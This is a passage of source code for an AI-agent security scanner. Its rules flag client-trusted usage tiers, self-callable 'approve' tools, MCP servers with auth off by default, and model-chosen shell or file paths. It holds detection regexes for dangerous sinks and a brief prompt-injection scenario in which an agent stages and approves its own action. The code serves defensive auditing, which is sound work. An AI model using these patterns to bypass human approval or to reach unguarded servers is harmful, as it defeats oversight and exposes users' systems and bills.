  const add = (name, index, how) => { if (TIER_NAME_RE.test(name)) out.push({ name, index, how }); };
  if (python) {
    // The parsed body and its aliases: data = await request.json(), and body model parameters.
    const alias = new Set(params);
    for (const m of win.matchAll(/^[ \t]*(\w+)\s*(?::[^=\n]{1,40})?=\s*(?:await\s+)?request\.(?:json\s*\(\s*\)|get_json\s*\([^)]*\)|json\b|args\b|form\b|values\b)/gm)) alias.add(m[1]);
    const names = [...alias].map(escRe).join("|");
    const getRe = new RegExp(String.raw`\b(?:request\.(?:json|args|form|values)${names ? "|" + names : ""})\s*(?:\.get\s*\(\s*|\[\s*)['"](\w+)['"]`, "g");
    for (const m of win.matchAll(getRe)) add(m[1], m.index, m[0]);
    if (names) for (const m of win.matchAll(new RegExp(String.raw`\b(?:${names})\s*\.\s*(\w+)\b(?!\s*\()`, "g"))) add(m[1], m.index, m[0]);
  } else {
    const REQ_BODY = String.raw`(?:req\.body|request\.body|req\.query|ctx\.request\.body|(?:await\s+)?(?:req|request|c\.req)\.json\s*\(\s*\)|JSON\.parse\s*\(\s*(?:event|req|request)\.body\s*\))`;
    const alias = new Set();
    for (const m of win.matchAll(new RegExp(String.raw`(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*(?::[^=;\n]{1,60})?=\s*(?:await\s+)?${REQ_BODY}`, "g"))) alias.add(m[1]);
    const src = String.raw`(?:${REQ_BODY}${alias.size ? "|" + [...alias].map(escRe).join("|") : ""})`;
    for (const m of win.matchAll(new RegExp(String.raw`(?:const|let|var)\s*\{([^}]{1,600})\}\s*(?::[^=;\n]{1,80})?=\s*(?:await\s+)?${src}(?![\w$])`, "g"))) {
      for (const part of m[1].split(",")) {
        const key = part.split(":")[0].split("=")[0].replace(/\.\.\./, "").trim();
        const local = part.includes(":") ? part.split(":")[1].split("=")[0].trim() : key;
        if (TIER_NAME_RE.test(key)) out.push({ name: local || key, index: m.index, how: `${key} from the request body` });
      }
    }
    for (const m of win.matchAll(new RegExp(String.raw`(?<![\w$.])${src}\s*(?:\?\.|\.)\s*(\w+)`, "g"))) add(m[1], m.index, m[0]);
    for (const m of win.matchAll(/searchParams\.get\s*\(\s*['"](\w+)['"]\s*\)/g)) add(m[1], m.index, m[0]);
  }
  return out;
}

const lineAround = (text, i) => {
  const a = text.lastIndexOf("\n", i - 1) + 1;
  const b = text.indexOf("\n", i);
  return { start: a, line: text.slice(a, b < 0 ? text.length : b) };
};
// A line that decides something: a branch, a comparison, a ternary or a table lookup.
const DECIDES_RE = /\b(?:if|elif|while|unless)\b|[=!]==?|[<>]=?(?!>)|\?(?![.?:])|\b(?:min|max|Math\.min|Math\.max)\s*\(/;

/** Where a client-sent tier value is used to decide something: { index, 0: text } or null. */
function decisionUse(win, s, python) {
  const hit = decisionLine(win, s, python);
  // A plan or tier name is often something else (a meal plan, a pricing page); it counts only when
  // the decision names a paid level or looks the value up in a limits or models table.
  if (hit && /plan|tier|subscription|membership|type/i.test(s.name) && !PAID_LEVEL_RE.test(hit[0])) return null;
  return hit;
}
const PAID_LEVEL_RE = /['"](?:free|pro|premium|plus|basic|starter|business|enterprise|paid|trial|team|unlimited|gold|silver|vip|max|ultra|hobby|growth|scale)['"]|\b[\w$]*(?:LIMIT|PLAN|TIER|MODEL|QUOTA|PRICE|CREDIT|limit|quota|Limit|Quota)s?\w*\s*\[/i;

function decisionLine(win, s, python) {
  const src = lineAround(win, s.index);
  const names = new Set([s.name]);
  // const plan = req.body.plan / plan = data.get('plan'): follow the local name too.
  const assigned = (python ? /^\s*([A-Za-z_]\w*)\s*=(?!=)/ : /(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=(?!=)/).exec(src.line);
  if (assigned) names.add(assigned[1]);
  // The source expression itself sits in a decision (if body.isPro / data.get('credits') <= 0).
  const exprLine = src.line.replace(/^\s*(?:const|let|var)\s+[^=]+=(?!=)/, "").replace(/^\s*[A-Za-z_]\w*\s*=(?!=)/, "");
  if (!/\{[^}]*\}\s*=/.test(src.line) && DECIDES_RE.test(exprLine) && !/^\s*(?:\/\/|#)/.test(src.line)) return { index: src.start, 0: src.line };
  for (const n of names) {
    const re = new RegExp(`(?<![\\w$.'"])${escRe(n)}(?![\\w$'"])`, "g");
    for (const m of win.matchAll(re)) {
      const l = lineAround(win, m.index);
      if (l.start === src.start) continue;
      if (/^\s*(?:\/\/|#|\*)/.test(l.line)) continue;
      const before = win.slice(l.start, m.index);
      const after = win.slice(m.index + n.length, l.start + l.line.length);
      // A plain assignment or pass-through (tier: tier, console.log(tier)) decides nothing.
      const decides = /\b(?:if|elif|while)\b/.test(before) || /^\s*(?:[=!]==?|[<>]=?|\?(?![.?])|\]|\s(?:in|not in|is)\b)/.test(after) || /(?:[=!]==?|[<>]=?|\[)\s*$/.test(before) || /\b(?:limit|limits|max|quota|allowed|model|models|LIMITS|MODELS|QUOTAS|PLANS|TIERS)\w*\s*(?:=(?!=)|:)\s*[^\n]*$/i.test(before) && /\?|\[|\|\|/.test(after + before);
      if (decides) return { index: l.start, 0: l.line };
    }
  }
  return null;
}

function scanTrustedTier(rel, text, python, add) {
  if (!LLM_CALL_RE.test(text)) return;
  if (/['"]use client['"]/.test(text)) return;
  const seen = new Set();
  const handlers = [];
  if (python) for (const m of text.matchAll(PY_ROUTE_RE)) handlers.push(handlerAround(text, m.index + m[0].length - 1, true));
  else for (const m of text.matchAll(HANDLER_START_JS_RE)) handlers.push(handlerAround(text, m.index, false));
  for (const h of handlers) {
    if (!h || seen.has(h.start)) continue;
    seen.add(h.start);
    const win = text.slice(h.start, h.end);
    if (!LLM_CALL_RE.test(win) && !/\b(?:openai|anthropic|gemini|llm|model|ai|chat|completion|agent)\w*\s*\.\s*\w+\s*\(/i.test(win)) continue;
    for (const s of tierSources(win, python, h.params || [])) {
      const decide = decisionUse(win, s, python);
      if (!decide) continue;
      const useAt = decide.index;
      // The server already checks the real plan: a lookup by the session user, a billing provider or a DB read of the plan.
      if (/\b(?:stripe|lemonsqueezy|paddle|revenuecat|polar)\b|getSubscription|get_subscription|getUserPlan|get_user_plan|getPlan\s*\(|fetchSubscription|checkSubscription|\.from\(\s*['"](?:subscriptions?|profiles|users|plans|customers|billing)['"]\)[^;]{0,200}\.eq\(\s*['"](?:user_?id|id)['"]/i.test(win)) continue;
      add("ai-spend.client-trusted-tier", h.start + useAt, {
        title: "AI route takes the user's plan, tier or remaining credits from the request",
        severity: "high",
        value: `${s.how.slice(0, 60)} decides limits or model choice here: ${decide[0].trim().slice(0, 80)}`,
        why: "Risk: this route calls a paid model and decides how much the caller may use (their tier, plan, pro or free flag, credits left or usage so far) from a value the client sent. Anyone can edit the request (devtools, curl) to claim a paid plan, unlimited credits or zero usage, and run your most expensive model as often as they like, and the bill lands on you.",
        fix: "Fix: ignore plan, tier, credit and usage fields from the client. Look them up on the server from the verified session user (your users or subscriptions table, or the billing provider), count usage on the server, and enforce the limit there before the model call. Prove it: as a free user, call this route with the body changed to claim the top tier (tier: 'pro', isPro: true, credits: 999999, usage: 0) and assert the free limit and model still apply; re-run Caelo and this finding is gone.",
      });
      break;
    }
  }
}

// ---- Tool definitions shared by rules 3 and 5 ------------------------------------------------------
/** Agent tool definitions in a file: name, where it is, its handler text and its parameter names. */
function toolDefs(text, python) {
  const out = [];
  if (python) {
    const re = /^[ \t]*@(?:[\w.]+\.)?(?:tool|function_tool|call_tool|kernel_function|ai_function|ai_tool|register_tool|tool_plain|llm\.ai_callable)\b[^\n]*\n(?:[ \t]*@[^\n]*\n)*[ \t]*(?:async\s+)?def\s+(\w+)\s*\(/gm;
    for (const m of text.matchAll(re)) {
      const defAt = m.index + m[0].lastIndexOf("def ");
      out.push({ name: m[1], index: m.index, body: pyBody(text, defAt), params: pyParams(text, defAt).filter((p) => !/^(?:ctx|context|run_context|wrapper|tool_context|config)$/.test(p)) });
    }
    // class X(BaseTool): name = "x" ... def _run(self, a)
    for (const m of text.matchAll(/^class\s+(\w+)\s*\([^)]*(?:BaseTool|Tool)\b[^)]*\)\s*:/gm)) {
      const body = pyBody(text, m.index);
      const nm = /\bname\s*(?::\s*str)?\s*=\s*["']([\w-]+)["']/.exec(body);
      const run = /def\s+_?a?run\s*\(\s*self\s*,?([^)]*)\)/.exec(body);
      if (!run) continue;
      const runBody = pyBody(text, m.index + run.index);
      out.push({ name: nm ? nm[1] : m[1], index: m.index, body: runBody, params: run[1].split(",").map((p) => p.split(/[:=]/)[0].replace(/^\*+/, "").trim()).filter((p) => /^[A-Za-z_]\w*$/.test(p) && !/^(?:run_manager|config|kwargs|args)$/.test(p)) });
    }
    // Schema dicts: {"name": "x", ... "parameters": ...}
    for (const m of text.matchAll(/["']name["']\s*:\s*["']([\w-]{2,64})["']\s*,[\s\S]{0,600}?["'](?:parameters|input_schema|inputSchema)["']\s*:/g)) out.push({ name: m[1], index: m.index, body: "", params: [], schema: true });
    for (const m of text.matchAll(/\b(?:Tool|StructuredTool\.from_function|FunctionTool(?:\.from_defaults)?)\s*\(\s*(?:[^)]{0,200}?)name\s*=\s*["']([\w-]+)["']/g)) out.push({ name: m[1], index: m.index, body: "", params: [], schema: true });
    return out;
  }
  // MCP: server.tool('x', ...), registerTool('x', ...)
  for (const m of text.matchAll(/\.\s*(?:tool|registerTool|addTool)\s*\(\s*['"`]([\w.-]+)['"`]/g)) {
    const open = m.index + m[0].indexOf("(");
    out.push({ name: m[1], index: m.index, body: inner(text, open, 30000), params: handlerParams(inner(text, open, 30000)) });
  }
  // AI SDK: x: tool({ description, parameters, execute: async ({ a }) => ... })
  for (const m of text.matchAll(/(?:^|[{,\s])['"]?([\w$-]+)['"]?\s*:\s*(?:createTool|tool|defineTool|betaZodTool|zodFunction)\s*\(\s*\{/g)) {
    const open = m.index + m[0].lastIndexOf("{");
    const body = inner(text, open, 30000);
    const nm = /\b(?:name|id)\s*:\s*['"`]([\w.-]+)['"`]/.exec(body);
    out.push({ name: nm ? nm[1] : m[1], index: m.index, body, params: handlerParams(body) });
  }
  // new DynamicTool({ name, func }), new DynamicStructuredTool({...}), tool(fn, { name: 'x' }) (LangChain JS)
  for (const m of text.matchAll(/new\s+(?:DynamicTool|DynamicStructuredTool|FunctionTool|Tool)\s*\(\s*\{|(?<![\w$.])tool\s*\(\s*(?:async\s*)?(?:\(|function)/g)) {
    const open = m.index + m[0].search(/[{(](?=[^{(]*$)/);
    const body = inner(text, text.indexOf("(", m.index), 30000);
    const nm = /\bname\s*:\s*['"`]([\w.-]+)['"`]/.exec(body);
    if (!nm) continue;
    out.push({ name: nm[1], index: m.index, body, params: handlerParams(body) });
    void open;
  }
  // OpenAI style JSON schemas: { name: 'x', description, parameters: {...} } / function: { name: 'x' }
  for (const m of text.matchAll(/["']?name["']?\s*:\s*["']([\w-]{2,64})["']\s*,[\s\S]{0,600}?["']?(?:parameters|input_schema|inputSchema)["']?\s*:/g)) out.push({ name: m[1], index: m.index, body: "", params: [], schema: true });
  return out;
}

function handlerParams(body) {
  const h = /(?:execute|func|handler|run|callback|invoke)\s*:\s*(?:async\s*)?(?:function\s*\w*\s*)?\(\s*(\{[^}]{0,400}\}|[A-Za-z_$][\w$]*)?|(?:async\s+)?(?:execute|handler|run|func|invoke)\s*\(\s*(\{[^}]{0,400}\}|[A-Za-z_$][\w$]*)?|^\s*(?:['"`][^'"`]*['"`]\s*,\s*)?(?:[^,]{0,2000}?,\s*)?(?:async\s*)?\(\s*(\{[^}]{0,400}\}|[A-Za-z_$][\w$]*)?\s*(?::[^)]{0,80})?\)\s*(?::\s*[^=]{1,80})?=>/.exec(body);
  if (!h) return [];
  const raw = h[1] || h[2] || h[3] || "";
  return raw.replace(/^\{|\}$/g, "").split(",").map((p) => p.split(":")[0].split("=")[0].replace(/\.\.\./, "").trim()).filter((p) => /^[A-Za-z_$][\w$]*$/.test(p));
}

// ---- Rule 3: agent.fake-approval-tool --------------------------------------------------------------
const CONFIRM_NAME_RE = /(?:^|[_.-])(?:confirm|approve|approval|authori[sz]e|accept|execute_staged|run_staged|apply_staged|commit_staged)(?:[_.-]|$)|^(?:confirm|approve|authori[sz]e)[A-Z_]|[a-z](?:Confirm|Approve|Approval)$|^(?:confirm|approve|authori[sz]e)$/;
const STAGE_RE = /\bstag(?:e|ed|ing)\b|\bpending\b|awaiting (?:confirmation|approval)|requires? (?:explicit )?(?:human |user )?(?:confirmation|approval)|human[- ]in[- ]the[- ]loop|\bHITL\b|call\s+\w*(?:confirm|approve)\w*|(?:confirm|approve)\w*\s+(?:to|with)\s+(?:execute|run|apply|proceed|send)|not (?:yet )?(?:executed|run|applied|sent)|before (?:executing|running|applying|sending)/i;
const STAGE_NAME_RE = /(?:^|[_.-])(?:stage|propose|prepare|preview|draft|plan|request_?approval|request_?confirmation|queue)(?:[_.-]|$)|^(?:stage|propose|prepare|preview|request)[A-Z]/;
const DANGER_RE =
  /(?<![\w$.])(?:exec|execSync|spawn|spawnSync|execFile)\s*\(|child_process|subprocess\.|os\.system|\b(?:writeFile|writeFileSync|unlink|rmSync|rm|rmdir)\s*\(|\.(?:delete|destroy|remove|drop|send|transfer|charge|refund|post|put|patch)\s*\(|fetch\s*\([^)]*method\s*:\s*['"](?:POST|PUT|DELETE|PATCH)|requests\.(?:post|put|delete|patch)|sendMail|send_email|sendEmail|transfer|payout|withdraw|deploy|\bDROP\b|\bDELETE\s+FROM\b|shutil\.rmtree|os\.remove|write_text|write_bytes|open\s*\([^)]*['"][wa]/i;
const HUMAN_GATE_RE =
  /needsApproval|requireApproval|requiresApproval|require_approval|human_approval|humanApproval|interrupt\s*\(|elicit(?:Input|ation)?\s*\(|\.elicit\b|ctx\.elicit|input\s*\(\s*f?["'][^"']*(?:\[y\/n\]|\(y\/n\)|y\/N|Y\/n|confirm|proceed|approve)|readline|inquirer|prompts\s*\(|window\.confirm|\bconfirm\s*\(\s*['"`]|showConfirm|ConfirmDialog|approval_?token|approvalToken|signed_?approval|hmac/i;

const CONFIRM_WORDS = new Set(["confirm", "confirmed", "approve", "approved", "approval", "authorize", "authorise", "accept", "decide", "decision", "execute", "apply", "commit"]);
const STAGE_WORDS = new Set(["stage", "staged", "propose", "proposal", "proposed", "prepare", "preview", "draft", "plan", "request", "queue", "pending"]);
const tokens = (name) => name.replace(/([a-z0-9])([A-Z])/g, "$1_$2").toLowerCase().split(/[_.\-]+/).filter(Boolean);
const stemOf = (name) => tokens(name).filter((t) => !CONFIRM_WORDS.has(t) && !STAGE_WORDS.has(t)).join("_");

/** A sibling tool that stages what this confirm tool executes: the same stem once those verbs are gone. */
function gateSibling(c, defs) {
  const s = stemOf(c.name);
  if (s.length < 3) return false;
  return defs.some((d) => d.name !== c.name && !CONFIRM_NAME_RE.test(d.name) && stemOf(d.name) === s);
}

/** Prose somewhere else in the file (a tool result or description) tells the model to call it. */
function promptsCall(text, c) {
  const re = new RegExp(`(?<![\\w$])${escRe(c.name)}(?![\\w$])`, "g");
  for (const m of text.matchAll(re)) {
    if (Math.abs(m.index - c.index) < 120) continue;
    const l = lineAround(text, m.index).line;
    // Inside a string with other words: "Call shell_run_confirm with id=...".
    if (/['"`][^'"`]*\s[^'"`]*$/.test(l.slice(0, m.index - lineAround(text, m.index).start)) || /^[^'"`]*\s[^'"`]*['"`]/.test(l.slice(m.index - lineAround(text, m.index).start + c.name.length))) {
      if (/\b(?:call|use|run|invoke|then|after|before|approve|confirm|execute|via|or|and)\b|调用|或|→|->/i.test(l)) return true;
    }
  }
  return false;
}

function scanFakeApproval(rel, text, python, add) {
  const defs = toolDefs(text, python);
  if (defs.length < 2) return;
  const seenNames = new Set(defs.map((d) => d.name));
  const confirms = defs.filter((d) => CONFIRM_NAME_RE.test(d.name));
  if (!confirms.length) return;
  if (HUMAN_GATE_RE.test(text)) return;
  // The confirm tool must be the gate for another tool's action, not an action of its own
  // (approve_affiliate, confirm_booking): a sibling with the same stem that stages, prepares or
  // proposes it, or other text that tells the model to call the confirm tool next.
  const c = confirms.find((d) => !quotedOnLine(text, d.index) && (gateSibling(d, defs) || promptsCall(text, d)));
  if (!c) return;
  // What it confirms must do something with side effects (here, or in a function it calls).
  // (The executor often lives in another module, so the tool's own name and text count too.)
  if (!DANGER_RE.test(c.body || "") && !DANGER_RE.test(text) && !/shell|command|exec|write|delete|remove|send|transfer|pay|deploy|email|publish|post|order|trade|purchase|buy|sell|refund|portfolio|file|database|sql|merge|push/i.test(`${c.name} ${stemOf(c.name)} ${(c.body || "").slice(0, 600)}`)) return;
  const others = [...seenNames].filter((n) => n !== c.name).slice(0, 4);
  add("agent.fake-approval-tool", c.index, {
    title: `The approval step "${c.name}" is a tool the model can call itself`,
    severity: "high",
    value: `tool "${c.name}" is registered beside ${others.map((n) => `"${n}"`).join(", ")}; the model can stage an action and then confirm it, with no human round trip`,
    why: "Risk: the code looks like it has human approval (an action is staged, then confirmed), but the confirm or approve step is just another tool in the same tool list. The model can call it on its own, so a prompt injection in a web page, issue, email or file the agent reads can stage a dangerous action (a shell command, a file write, a payment, a message) and approve it in the next step. The approval protects nothing. Caelo's labelling bar treats a confirm tool the model can call as fake approval.",
    fix: "Fix: take the approval out of the model's reach. Do not expose confirm or approve as a tool; pause the run and ask the person in your own UI or CLI (AI SDK needsApproval, LangGraph interrupt(), MCP elicitation, a y/n prompt), or require a one-time approval token that only your UI can mint and the model never sees. Prove it: a test where the model's tool calls are scripted to stage an action and then call the confirm tool asserts the action does not run until a human approves outside the tool list; re-run Caelo and this finding is gone.",
  });
}

// ---- Rule 4: mcp.auth-default-off ------------------------------------------------------------------
const MCP_SERVER_RE =
  /@modelcontextprotocol\/sdk\/server|\bnew\s+McpServer\b|\bMcpServer\s*\(|FastMCP|from mcp\.server|from mcp import\b|import mcp\.server|createMcpHandler|from ['"]mcp-handler['"]|@vercel\/mcp-adapter|setRequestHandler\(\s*CallToolRequestSchema/;
const HTTP_RE =
  /StreamableHTTPServerTransport|SSEServerTransport|transport\s*=\s*["'](?:streamable-http|sse|http)["']|\.(?:streamable_http_app|sse_app|http_app)\s*\(|createMcpHandler\s*\(|transportType\s*:\s*["'](?:httpStream|sse)["']|express\s*\(\s*\)|\.listen\s*\(|uvicorn\.run|FastAPI\s*\(|Flask\s*\(|new\s+Hono\b|createServer\s*\(|web\.Application\s*\(|Starlette\s*\(/;
const AGENT_SERVER_RE = /\b(?:agent|Agent|tools?\b|tool_calls?|function_call|langchain|langgraph|crewai|autogen|llama_index|openai|anthropic)\b/;
const AUTH_WORD = String.raw`(?:auth|AUTH|Auth|token|TOKEN|Token|api_?key|API_?KEY|apiKey|ApiKey|bearer|BEARER|Bearer|secret|SECRET|password|PASSWORD|oauth|OAUTH|OAuth|jwt|JWT)`;

/** Ways an auth check is switched by config that is off when nothing is set. */
function authDefaultOff(text, python) {
  const hits = [];
  // An enable flag that defaults to off: AUTH_ENABLED === 'true', getenv("REQUIRE_AUTH", "false"), auth: bool = False.
  const flagRes = python
    ? [
        new RegExp(String.raw`os\.(?:getenv|environ\.get)\s*\(\s*["']\w*(?:${AUTH_WORD})\w*(?:ENABLED?|REQUIRED?|ON)\w*["']\s*(?:,\s*["']?(?:false|False|0|no|off|)["']?)?\s*\)`, "g"),
        new RegExp(String.raw`^[ \t]*\w*(?:auth|token|api_key)\w*(?:enabled?|required?|_on)\w*\s*:\s*bool\s*=\s*False\b`, "gim"),
        new RegExp(String.raw`["']--\w*(?:auth|token|api-key)\w*["'][^\n]{0,120}action\s*=\s*["']store_true["']`, "gi"),
      ]
    : [
        new RegExp(String.raw`process\.env\.\w*(?:${AUTH_WORD})\w*(?:ENABLED?|REQUIRED?|ON)\w*\s*===?\s*['"](?:true|1|yes|on)['"]`, "g"),
        new RegExp(String.raw`(?:const|let|var)\s+\w*(?:auth|Auth|token|Token|apiKey|ApiKey)\w*(?:Enabled|Required|On)\w*\s*=\s*[^;\n]{0,80}?(?:\?\?\s*false|\|\|\s*false|===?\s*['"](?:true|1)['"])`, "g"),
        new RegExp(String.raw`\b\w*(?:auth|Auth|token|Token|apiKey|ApiKey)\w*(?:Enabled|Required)\w*\s*[:=]\s*false\b`, "g"),
      ];
  for (const re of flagRes) for (const m of text.matchAll(re)) hits.push({ index: m.index, how: m[0].trim().slice(0, 90), kind: "flag" });
  // Optional auth: the check only runs when a key is configured, so with no key every request passes.
  const optRes = python
    ? [new RegExp(String.raw`^[ \t]*if\s+(?:self\.)?(\w*(?:${AUTH_WORD})\w*)\s+and\s+[^\n]{0,160}(?:!=|not\s+in|not\s+\w)`, "gm"), new RegExp(String.raw`^[ \t]*if\s+not\s+(?:self\.)?(\w*(?:${AUTH_WORD})\w*)\s*:\s*\n[ \t]*(?:return\s+await\s+call_next|return\s+(?:True|None)\b|pass\b)`, "gm")]
    : [
        new RegExp(String.raw`if\s*\(\s*(?:this\.|config\.|options\.|opts\.)?(\w*(?:${AUTH_WORD})\w*)\s*&&\s*[^\n)]{0,200}(?:!==?|!\s*\w)`, "g"),
        new RegExp(String.raw`if\s*\(\s*!\s*(?:this\.|config\.|options\.|opts\.)?(\w*(?:${AUTH_WORD})\w*)\s*\)\s*(?:\{\s*)?(?:return\s+next\s*\(\s*\)|next\s*\(\s*\)\s*;?\s*return|return\s+true\b)`, "g"),
      ];
  for (const re of optRes) for (const m of text.matchAll(re)) {
    // The key must come from config that can be unset, not a value the code requires at startup.
    const name = m[1];
    // `if KEY and <x> != KEY` is an auth check only when <x> comes from the request. `if secret_key and
    // secret_key not in invalid_keys` picks a provider key from config; nothing is checked.
    const rest = m[0].slice(m[0].indexOf(name) + name.length);
    if (/^\s*(?:and|&&)/.test(rest) && !/request|\breq\b|header|authori[sz]ation|bearer|provided|incoming|supplied|client|x[-_]api[-_]key|credential|token|password|query|params|cookie/i.test(rest)) continue;
    // A missing key that stops startup (always, or for any non-local bind) makes auth required.
    const required = new RegExp(String.raw`(?:\bif|\belif|&&|\|\||\band|\bor)\s*\(?\s*(?:not\s+|!\s*)(?:self\.|this\.|config\.)?${escRe(name)}\b[^\n]{0,80}[\s\S]{0,160}?\b(?:throw|raise|reject|process\.exit|sys\.exit|exit\(|Error\()`).test(text);
    if (required) continue;
    // The value must come from config that can be left unset (env, CLI, options), not a constant.
    const def = new RegExp(String.raw`(?<![\w$.])${escRe(name)}\s*(?::[^=\n]{1,60})?=(?!=)\s*([^\n;]{1,200})`).exec(text);
    const fromConfig = def ? /process\.env|os\.(?:getenv|environ)|Deno\.env|import\.meta\.env|\bconfig\b|\bsettings\b|options|opts|argv|args\.|environ|getenv|\.get\(\s*["']\w*(?:KEY|TOKEN|SECRET)/i.test(def[1]) : /\b(?:this|self|config|options|opts|settings)\.$/.test(m[0].slice(0, m[0].indexOf(name)).replace(/\s+/g, ""));
    if (!fromConfig) continue;
    hits.push({ index: m.index, how: m[0].trim().replace(/\s+/g, " ").slice(0, 90), kind: "optional" });
  }
  return hits;
}

function scanAuthDefaultOff(rel, text, python, add) {
  const mcp = MCP_SERVER_RE.test(text);
  if (!mcp && !(AGENT_SERVER_RE.test(text) && LLM_CALL_RE.test(text))) return;
  if (!HTTP_RE.test(text)) return;
  // stdio-only MCP servers have no network surface.
  if (mcp && /StdioServerTransport|stdio_server|transport\s*=\s*["']stdio["']/.test(text) && !/StreamableHTTPServerTransport|SSEServerTransport|streamable[-_]http|sse_app|http_app|transport\s*=\s*["'](?:sse|http|streamable-http)/.test(text)) return;
  const hits = authDefaultOff(text, python).filter((h) => !quotedOnLine(text, h.index));
  if (!hits.length) return;
  const anyHost = /(?:host\s*[:=]\s*|listen\s*\([^)]*?|HOST\s*(?:\|\||\?\?|or)\s*|(?:getenv|environ\.get)\(\s*["']\w*HOST["']\s*,\s*)["'](?:0\.0\.0\.0|::)["']|--host[= ]0\.0\.0\.0/.test(text);
  const localOnly = /(?:host\s*[:=]\s*|listen\s*\([^)]*?|HOST\s*(?:\|\||\?\?)\s*|getenv\(\s*["']\w*HOST["']\s*,\s*)["'](?:127\.0\.0\.1|localhost)["']/.test(text) && !anyHost;
  // Python servers (uvicorn, FastMCP) bind localhost unless told otherwise; Node's listen(port) binds every interface.
  const exposed = anyHost || (!python && !localOnly && /\.listen\s*\(\s*[\w.]+\s*(?:,\s*(?:\(\)|function|async|\w+\s*=>)|\))/.test(text)) || /Dockerfile|fly\.toml|render\.yaml|vercel|railway|cloud ?run/i.test(text) || (!python && /createMcpHandler|@vercel\/mcp-adapter/.test(text));
  if (localOnly || !exposed) return;
  const h = hits[0];
  add("mcp.auth-default-off", h.index, {
    title: `${mcp ? "MCP" : "Agent"} HTTP server runs with auth off unless someone turns it on`,
    severity: "high",
    value: `${h.kind === "flag" ? "auth is switched on by a setting that defaults to off" : "auth is checked only when a key is configured"}: ${h.how}${anyHost ? "; binds 0.0.0.0" : ""}`,
    why: `Risk: the auth check on this ${mcp ? "MCP" : "agent"} server depends on a flag, option or key that is off or empty by default, and the server listens beyond localhost. A deploy that forgets the setting (the default) serves every tool to anyone who can reach the port: no sign-in, no token, with the server's own credentials, files and paid model access. The MCP security best practices say an HTTP server should require authorization.`,
    fix: "Fix: make auth the default: refuse to start (or refuse every request with 401) when no token or OAuth config is set, and make any opt-out explicit and local only (an ALLOW_UNAUTHENTICATED_LOCAL flag that also forces a 127.0.0.1 bind). Prove it: start the server with no auth settings and send tools/list (curl -i -X POST <url> -d '{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"tools/list\"}'); assert it refuses to start or returns 401; re-run Caelo and this finding is gone.",
  });
}

// ---- Rule 5: agent.tool-arg-to-exec ----------------------------------------------------------------
const SHELL_JS_RE = /(?<![\w$.])(?:exec|execSync|execa|execaSync|execaCommand|execaCommandSync|spawn|spawnSync|execFile|execFileSync)\s*\(|(?:child_process|cp|childProcess)\s*\.\s*(?:exec|execSync|spawn|spawnSync|execFile|execFileSync)\s*\(|\$`/g;
const SHELL_PY_RE = /\bsubprocess\.(?:run|call|check_call|check_output|Popen|getoutput|getstatusoutput)\s*\(|\bos\.(?:system|popen)\s*\(|asyncio\.create_subprocess_(?:shell|exec)\s*\(/g;
const FS_JS_RE = /(?<![\w$.])(?:fs(?:Promises)?\s*\.\s*(?:promises\s*\.\s*)?|fsp\s*\.\s*)?(?:readFile|writeFile|appendFile|unlink|rm|createReadStream|createWriteStream)(?:Sync)?\s*\(/g;
const FS_PY_RE = /(?<![\w.])open\s*\(|\.(?:read_text|write_text|read_bytes|write_bytes|unlink)\s*\(|\bos\.(?:remove|unlink)\s*\(|\bshutil\.(?:rmtree|copy\w*|move)\s*\(/g;
const PATH_GUARD_RE =
  /startsWith\s*\(|is_relative_to\s*\(|relative_to\s*\(|commonpath|realpath|resolve\(\)\.parents|allowed_?(?:dirs?|directories|paths?|roots?|folders?)|allowedDirectories|ALLOWED_\w+|allow_?list|white_?list|sandbox\w*|validatePath|validate_path|assertInside|isPathAllowed|is_path_allowed|isWithin|is_within|isInside|is_safe_path|isSafePath|safe_?join|secure_filename|path\.relative\s*\(|['"]\.\.['"]|chroot|ROOT_DIR|BASE_DIR|WORKSPACE_?(?:ROOT|DIR)|resolveSafe|ensureInside|within_root|safe_?path|safePath|resolve_?path\s*\(|resolvePath\s*\(|_resolve\s*\(|sanitize_?path|sanitizePath|normalize_?path/i;
const CMD_GUARD_RE = /allowed_?commands|ALLOWED_COMMANDS|SAFE_COMMANDS|BLOCKED_COMMANDS|DANGEROUS_\w+|blocklist|block_?list|deny_?list|denylist|allow_?list|white_?list|commandAllow\w*|COMMAND_ALLOW\w*|\.includes\s*\(\s*(?:cmd|command|bin|program)\b|\bin\s+(?:ALLOWED|SAFE)\w*|shlex\.quote|shellescape|shell-quote|escapeShellArg|is_safe_command|isSafeCommand|validate_?command|validateCommand|docker|e2b|Sandbox|sandbox|firejail|bubblewrap|nsjail|gvisor|modal\.|daytona/i;
// A model's reply, parsed: what an agent loop reads a command or a path out of.
const MODEL_OUT_RE =
  /tool_calls?\b|function_call\b|\.function\.arguments|\b(?:json\.loads|JSON\.parse)\s*\(\s*(?:[\w.]+\.)?(?:response|completion|reply|answer|content|llm_output|model_output|llm_response|ai_response|aiResponse|modelOutput|completion_text|output_text)\b|\.choices\b|\.output_text\b|\.content\s*\[\s*0\s*\]\s*\.\s*text\b|\b(?:response|completion|reply|answer|res|result|llm_output|model_output|output|msg|message|json_msg|parsed|action|step|plan|decision)\b\s*(?:\.get\s*\(|\[)\s*['"](?:command|cmd|executable|shell|code|script|bash)['"]/i;

function shellSinks(body, python) {
  const out = [];
  for (const m of body.matchAll(python ? SHELL_PY_RE : SHELL_JS_RE)) {
    const open = body.indexOf("(", m.index);
    const args = m[0] === "$`" ? body.slice(m.index, body.indexOf("`", m.index + 2) + 1) : inner(body, open, 1500);
    const first = m[0] === "$`" ? args : args.split(/,(?![^([{]*[)\]}])/)[0];
    const call = m[0].replace(/\s*\($/, "").replace(/^(?:child_process|cp|childProcess)\s*\.\s*/, "");
    const shellOn = /shell\s*[:=]\s*(?:true|True)/.test(args) || /^(?:exec|execSync|execaCommand|execaCommandSync)$|system|popen|getoutput|getstatusoutput|create_subprocess_shell|^\$`/.test(call);
    const listCmd = /^\s*\[/.test(first);
    out.push({ index: m.index, call: m[0].replace(/\s*\($/, ""), first, args, shellOn, listCmd });
  }
  return out;
}

function scanToolExec(rel, text, python, add) {
  // Course chapters and sample folders are run by a learner on their own machine.
  if (COURSE_PATH_RE.test(rel)) return;
  const mcpFile = MCP_SERVER_RE.test(text);
  let n = 0;
  const report = (index, toolName, hit) => {
    n++;
    const shell = hit.kind === "shell";
    add("agent.tool-arg-to-exec", index, {
      title: shell ? `Agent tool "${toolName}" runs a shell command built from what the model chose` : `Agent tool "${toolName}" reads or writes any path the model names`,
      severity: "high",
